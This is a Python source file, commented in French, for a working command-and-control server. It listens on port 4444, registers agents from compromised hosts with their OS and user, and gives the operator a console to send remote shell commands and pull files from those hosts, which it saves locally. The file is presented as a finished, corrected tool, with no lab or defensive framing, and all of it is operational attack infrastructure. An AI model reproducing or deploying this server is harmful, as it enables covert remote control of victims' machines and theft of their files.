#!/usr/bin/env python3
"""
Serveur C2 Simple - Version Corrigée
"""

import socket
import threading
import json
import base64
import datetime
from datetime import datetime

class C2Server:
    def __init__(self, host='0.0.0.0', port=4444):
        self.host = host
        self.port = port
        self.agents = {}
        self.lock = threading.Lock()
        self.running = False
        
    def start(self):
        self.server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.server.bind((self.host, self.port))
        self.server.listen(5)
        self.running = True
        
        print(f"[+] Serveur C2 démarré sur {self.host}:{self.port}")
        print("[+] En attente de connexions...\n")
        
        accept_thread = threading.Thread(target=self.accept_connections)
        accept_thread.daemon = True
        accept_thread.start()
        
        self.cli()
    
    def accept_connections(self):
        while self.running:
            try:
                client, addr = self.server.accept()
                agent_thread = threading.Thread(target=self.handle_agent, args=(client, addr))
                agent_thread.daemon = True
                agent_thread.start()
            except:
                break
    
    def recv_data(self, sock):
        """Reçoit données avec taille préfixée"""
        try:
            # Taille sur 4 bytes
            size_data = sock.recv(4)
            if not size_data:
                return None
            size = int.from_bytes(size_data, 'big')
            
            # Données
            data = b''
            while len(data) < size:
                chunk = sock.recv(min(size - len(data), 4096))
                if not chunk:
                    return None
                data += chunk
            return data.decode()
        except:
            return None
    
    def send_data(self, sock, data):
        """Envoie données avec taille préfixée"""
        try:
            encoded = json.dumps(data).encode()
            size = len(encoded).to_bytes(4, 'big')
            sock.sendall(size + encoded)
            return True
        except:
            return False
    
    def handle_agent(self, client, addr):
        agent_id = None
        try:
            # Beacon initial
            data = self.recv_data(client)
            if not data:
                return
            
            agent_info = json.loads(data)
            agent_id = agent_info.get('id', f"{addr[0]}:{addr[1]}")
            
            with self.lock:
                self.agents[agent_id] = {
                    'socket': client,
                    'info': agent_info,
                    'ip': addr[0],
                    'last_seen': datetime.now(),
                    'status': 'online'
                }
            
            print(f"\n[+] Agent connecté: {agent_id}")
            print(f"    IP: {addr[0]}")
            print(f"    OS: {agent_info.get('os', 'Unknown')}")
            print(f"    User: {agent_info.get('user', 'Unknown')}")
            print("c2> ", end='', flush=True)
            
            # Boucle réception
            while self.running:
                response = self.recv_data(client)
                if not response:
                    break
                
                try:
                    data = json.loads(response)
                except:
                    continue
                
                with self.lock:
                    if agent_id in self.agents:
                        self.agents[agent_id]['last_seen'] = datetime.now()
                
                # Traitement réponse
                if data.get('error'):
                    print(f"\n[-] Erreur de {agent_id}: {data['error']}")
                
                elif 'filename' in data:
                    # FICHIER REÇU - Sauvegarde
                    try:
                        content = base64.b64decode(data['output'])
                        filename = f"downloaded_{data['filename']}"
                        with open(filename, 'wb') as f:
                            f.write(content)
                        print(f"\n[+] Fichier reçu: {filename}")
                        print(f"    Taille: {len(content)} bytes")
                        print(f"    De: {agent_id}")
                    except Exception as e:
                        print(f"\n[-] Erreur sauvegarde: {e}")
                
                else:
                    # Réponse normale
                    print(f"\n[+] Réponse de {agent_id}:")
                    output = data.get('output', '')
                    if output:
                        print(output)
                
                print("c2> ", end='', flush=True)
                
        except Exception as e:
            print(f"\n[-] Erreur agent {agent_id}: {e}")
        finally:
            if agent_id:
                self.remove_agent(agent_id)
    
    def remove_agent(self, agent_id):
        with self.lock:
            if agent_id in self.agents:
                try:
                    self.agents[agent_id]['socket'].close()
                except:
                    pass
                del self.agents[agent_id]
                print(f"\n[-] Agent déconnecté: {agent_id}")
                print("c2> ", end='', flush=True)
    
    def send_command(self, agent_id, command):
        with self.lock:
            if agent_id not in self.agents:
                print(f"[-] Agent {agent_id} non trouvé")
                return False
            
            agent = self.agents[agent_id]
            return self.send_data(agent['socket'], {'command': command})
    
    def list_agents(self):
        print("\n[+] Agents connectés:")
        with self.lock:
            for agent_id, info in self.agents.items():
                print(f"    [{agent_id}] {info['ip']} - {info['info'].get('os', '?')}")
    
    def cli(self):
        current_agent = None
        
        print("\nCommandes:")
        print("  agents              - Liste les agents")
        print("  use <id>            - Sélectionne un agent")
        print("  shell <cmd>         - Commande shell")
        print("  download <chemin>   - Télécharge un fichier")
        print("  back                - Désélectionne l'agent")
        print("  exit                - Quitte\n")
        
        while self.running:
            try:
                prompt = f"c2[{current_agent}]> " if current_agent else "c2> "
                cmd = input(prompt).strip()
                
                if not cmd:
                    continue
                
                parts = cmd.split(maxsplit=1)
                action = parts[0].lower()
                arg = parts[1] if len(parts) > 1 else ""
                
                if action == 'exit':
                    self.shutdown()
                    break
                    
                elif action == 'agents':
                    self.list_agents()
                    
                elif action == 'use':
                    if arg in self.agents:
                        current_agent = arg
                        print(f"[+] Agent {arg} sélectionné")
                    else:
                        print(f"[-] Agent non trouvé")
                        
                elif action == 'back':
                    current_agent = None
                    
                elif action in ['shell', 'download']:
                    if current_agent:
                        self.send_command(current_agent, cmd)
                    else:
                        print("[-] Sélectionnez un agent d'abord (use <id>)")
                        
                else:
                    print("[-] Commande inconnue")
                    
            except KeyboardInterrupt:
                print("\n[!] Utilisez 'exit' pour quitter")
            except Exception as e:
                print(f"[-] Erreur: {e}")
    
    def shutdown(self):
        print("\n[*] Arrêt...")
        self.running = False
        with self.lock:
            for info in self.agents.values():
                try:
                    info['socket'].close()
                except:
                    pass
        try:
            self.server.close()
        except:
            pass
        print("[+] Arrêté")

if __name__ == '__main__':
    server = C2Server(host='0.0.0.0', port=4444)
    server.start()